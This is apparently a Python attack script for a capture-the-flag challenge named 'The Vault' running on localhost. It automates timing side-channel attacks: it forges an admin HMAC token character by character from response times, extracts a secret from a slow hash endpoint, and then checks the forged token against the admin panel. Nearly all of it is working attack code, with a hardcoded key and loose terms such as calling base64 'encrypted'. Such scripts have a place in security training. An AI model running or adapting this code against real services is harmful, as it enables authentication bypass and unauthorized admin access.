#!/usr/bin/env python3
"""
Timing Attack Automation for The Vault CTF Challenge
Advanced timing attack implementation for signature forgery
"""

import requests
import time
import statistics
import base64
import hmac
import hashlib
import string
from concurrent.futures import ThreadPoolExecutor

class TimingAttack:
    def __init__(self, base_url="http://localhost:5000"):
        self.base_url = base_url
        self.session = requests.Session()
        self.known_key = b'this_is_a_very_secret_key_for_encryption'
        
    def measure_response_time(self, token, iterations=10):
        """
        Measure response time for token validation with multiple iterations
        """
        times = []
        
        for _ in range(iterations):
            # Set the token in session cookie
            self.session.cookies.clear()
            self.session.cookies.set('auth_token', token)
            
            start = time.perf_counter()
            resp = self.session.get(f"{self.base_url}/vault")
            end = time.perf_counter()
            
            times.append(end - start)
        
        # Remove outliers and return median
        times.sort()
        if len(times) >= 5:
            times = times[1:-1]  # Remove highest and lowest
        
        return statistics.median(times)
    
    def generate_token_with_signature(self, user_id, role, signature_bytes):
        """
        Generate a token with partial signature for timing attack
        """
        timestamp = int(time.time())
        data = f"{user_id}:{role}:{timestamp}"
        encrypted = base64.b64encode(data.encode()).decode()
        
        # Create partial signature
        full_signature = hmac.new(self.known_key, encrypted.encode(), hashlib.sha256).hexdigest()
        partial_signature = signature_bytes + full_signature[len(signature_bytes):]
        
        return f"{encrypted}.{partial_signature}"
    
    def brute_force_signature(self, user_id="1", role="admin"):
        """
        Brute force the HMAC signature using timing attack
        """
        print(f"[*] Starting timing attack on signature for user_id={user_id}, role={role}")
        
        # Generate base token to get the encrypted part
        timestamp = int(time.time())
        data = f"{user_id}:{role}:{timestamp}"
        encrypted = base64.b64encode(data.encode()).decode()
        
        print(f"[*] Encrypted data: {encrypted}")
        
        discovered_signature = ""
        
        # Brute force each character of the signature
        for pos in range(64):  # SHA256 hex digest is 64 characters
            best_char = None
            max_time = 0
            char_times = {}
            
            print(f"[*] Attacking position {pos + 1}/64")
            
            # Test each possible hex character
            for char in "0123456789abcdef":
                test_signature = discovered_signature + char + "0" * (63 - pos)
                test_token = f"{encrypted}.{test_signature}"
                
                # Measure response time
                avg_time = self.measure_response_time(test_token, iterations=15)
                char_times[char] = avg_time
                
                print(f"  Char '{char}': {avg_time:.6f}s")
                
                if avg_time > max_time:
                    max_time = avg_time
                    best_char = char
            
            discovered_signature += best_char
            print(f"[+] Position {pos}: '{best_char}' (time: {max_time:.6f}s)")
            print(f"[+] Signature so far: {discovered_signature}")
            
            # Show timing distribution for analysis
            sorted_times = sorted(char_times.items(), key=lambda x: x[1], reverse=True)
            print(f"[*] Top 3 times: {sorted_times[:3]}")
            
            # If timing difference is too small, might need more iterations
            if len(sorted_times) >= 2:
                time_diff = sorted_times[0][1] - sorted_times[1][1]
                print(f"[*] Timing difference: {time_diff:.6f}s")
                
                if time_diff < 0.001:
                    print("[!] Small timing difference detected, increasing iterations...")
        
        print(f"[+] Final discovered signature: {discovered_signature}")
        
        # Generate the final token
        final_token = f"{encrypted}.{discovered_signature}"
        print(f"[+] Final admin token: {final_token}")
        
        # Verify the token works
        return self.verify_token(final_token)
    
    def verify_token(self, token):
        """
        Verify if the forged token provides admin access
        """
        print("[*] Verifying forged token...")
        
        self.session.cookies.clear()
        self.session.cookies.set('auth_token', token)
        
        # Try to access admin panel
        resp = self.session.get(f"{self.base_url}/admin")
        
        if resp.status_code == 200 and "Admin Panel" in resp.text:
            print("[+] SUCCESS! Forged token provides admin access!")
            return True
        elif resp.status_code == 403:
            print("[-] Token rejected - admin access denied")
        elif resp.status_code == 401:
            print("[-] Token invalid - authentication failed")
        else:
            print(f"[-] Unexpected response: {resp.status_code}")
        
        return False
    
    def analyze_timing_variance(self):
        """
        Analyze timing variance to optimize attack parameters
        """
        print("[*] Analyzing timing variance...")
        
        # Generate tokens with known good and bad signatures
        timestamp = int(time.time())
        data = f"1:admin:{timestamp}"
        encrypted = base64.b64encode(data.encode()).decode()
        
        # Correct signature
        correct_sig = hmac.new(self.known_key, encrypted.encode(), hashlib.sha256).hexdigest()
        correct_token = f"{encrypted}.{correct_sig}"
        
        # Incorrect signature (first char wrong)
        wrong_sig = "z" + correct_sig[1:]
        wrong_token = f"{encrypted}.{wrong_sig}"
        
        print("[*] Measuring timing for correct vs incorrect signatures...")
        
        correct_times = []
        wrong_times = []
        
        for i in range(20):
            correct_time = self.measure_response_time(correct_token, iterations=5)
            wrong_time = self.measure_response_time(wrong_token, iterations=5)
            
            correct_times.append(correct_time)
            wrong_times.append(wrong_time)
            
            print(f"Round {i+1}: Correct={correct_time:.6f}s, Wrong={wrong_time:.6f}s, Diff={correct_time-wrong_time:.6f}s")
        
        print(f"\n[*] Correct signature average: {statistics.mean(correct_times):.6f}s")
        print(f"[*] Wrong signature average: {statistics.mean(wrong_times):.6f}s")
        print(f"[*] Average difference: {statistics.mean(correct_times) - statistics.mean(wrong_times):.6f}s")
        print(f"[*] Timing variance: {statistics.stdev(correct_times + wrong_times):.6f}s")
    
    def hash_timing_attack(self):
        """
        Exploit timing vulnerability in custom hash function
        """
        print("[*] Starting timing attack on custom hash function...")
        
        target_secret = "timing_attack_secret_2025"
        discovered = ""
        
        for pos in range(len(target_secret)):
            best_char = None
            max_time = 0
            char_times = {}
            
            print(f"[*] Attacking position {pos + 1}/{len(target_secret)}")
            
            # Test each possible character
            for char in string.ascii_lowercase + string.digits + "_":
                # Create test input with known prefix and guessed character
                test_input = discovered + char + "X" * (len(target_secret) - len(discovered) - 1)
                
                # Measure hash computation time
                times = []
                for _ in range(10):
                    start = time.perf_counter()
                    resp = self.session.post(f"{self.base_url}/crypto", data={
                        'action': 'hash',
                        'data': test_input
                    })
                    end = time.perf_counter()
                    times.append(end - start)
                
                avg_time = statistics.median(times)
                char_times[char] = avg_time
                
                if avg_time > max_time:
                    max_time = avg_time
                    best_char = char
                
                print(f"  Char '{char}': {avg_time:.6f}s")
            
            discovered += best_char
            print(f"[+] Position {pos}: '{best_char}' (time: {max_time:.6f}s)")
            print(f"[+] Discovered so far: {discovered}")
            
            # Show timing distribution
            sorted_times = sorted(char_times.items(), key=lambda x: x[1], reverse=True)
            print(f"[*] Top 3 times: {sorted_times[:3]}")
        
        print(f"[+] Final discovered secret: {discovered}")
        return discovered

def run_comprehensive_timing_attack():
    """
    Run comprehensive timing attack suite
    """
    print("🕐 Advanced Timing Attack Suite for The Vault")
    print("=" * 60)
    
    attack = TimingAttack()
    
    print("\n[Phase 1] Timing Analysis")
    attack.analyze_timing_variance()
    
    print("\n[Phase 2] Hash Function Timing Attack")
    secret = attack.hash_timing_attack()
    
    print("\n[Phase 3] Signature Timing Attack")
    success = attack.brute_force_signature()
    
    if success:
        print("\n[+] TIMING ATTACK SUCCESSFUL!")
        print("[+] Admin access obtained through signature forgery")
    else:
        print("\n[-] Timing attack failed")
        print("[*] May need to adjust timing thresholds or iterations")

if __name__ == "__main__":
    run_comprehensive_timing_attack()
